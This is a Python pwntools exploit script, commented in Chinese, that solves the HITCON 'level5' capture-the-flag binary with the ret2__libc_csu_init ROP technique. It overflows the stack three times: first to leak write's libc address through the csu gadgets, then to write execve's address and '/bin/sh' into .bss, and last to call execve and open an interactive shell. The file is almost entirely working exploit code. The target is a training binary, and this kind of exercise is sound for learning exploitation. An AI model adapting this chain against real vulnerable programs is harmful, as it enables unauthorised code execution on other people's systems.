#!/usr/bin/env python3
"""中级 ROP：HITCON level5 —— ret2__libc_csu_init。

利用链：
1) 栈溢出 -> libc_csu_init 尾部 gadget 控制 rbx/rbp/r12/r13/r14/r15
2) libc_csu_init 头部 gadget 调用 write(1, write@got, 8) 泄露 libc 地址，并返回 main
3) 再次溢出 -> read(0, bss, 16) 写入 execve 地址与 "/bin/sh"
4) 第三次溢出 -> 调用 execve(bss+8, 0, 0) 获得 shell
"""
import time
from pwn import context, process, ELF, flat, p64, u64

context.arch = "amd64"
context.log_level = "info"

HERE = __import__("pathlib").Path(__file__).resolve().parent
level5 = ELF(str(HERE / "level5"), checksec=False)
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6", checksec=False)

write_got = level5.got["write"]
read_got = level5.got["read"]
main_addr = level5.sym["main"]
bss_base = level5.bss()

CSU_END = 0x000000000040061A   # pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
CSU_FRONT = 0x0000000000400600  # mov rdx,r13; mov rsi,r14; mov edi,r15d; call [r12+rbx*8]

io = process(str(HERE / "level5"))


def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload = b"a" * 0x80 + b"b" * 8           # buf[128] + saved rbp
    payload += p64(CSU_END)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(CSU_FRONT)
    payload += b"a" * 0x38                      # 6 个 pop 的栈空间 + add rsp,8
    payload += p64(last)                        # 调用结束后回到 main
    io.send(payload)
    time.sleep(0.5)


# 1) 泄露 write 的真实地址
io.recvuntil(b"Hello, World\n")
csu(0, 1, write_got, 8, write_got, 1, main_addr)
write_addr = u64(io.recv(8))
libc_base = write_addr - libc.sym["write"]
execve_addr = libc_base + libc.sym["execve"]
print(f"[*] write   = {write_addr:#x}")
print(f"[*] libc    = {libc_base:#x}")
print(f"[*] execve  = {execve_addr:#x}")

# 2) 向 bss 写入 execve 地址与 /bin/sh 字符串
io.recvuntil(b"Hello, World\n")
csu(0, 1, read_got, 16, bss_base, 0, main_addr)
io.send(p64(execve_addr) + b"/bin/sh\x00")

# 3) 执行 execve(bss+8, 0, 0)
io.recvuntil(b"Hello, World\n")
csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)
io.interactive()
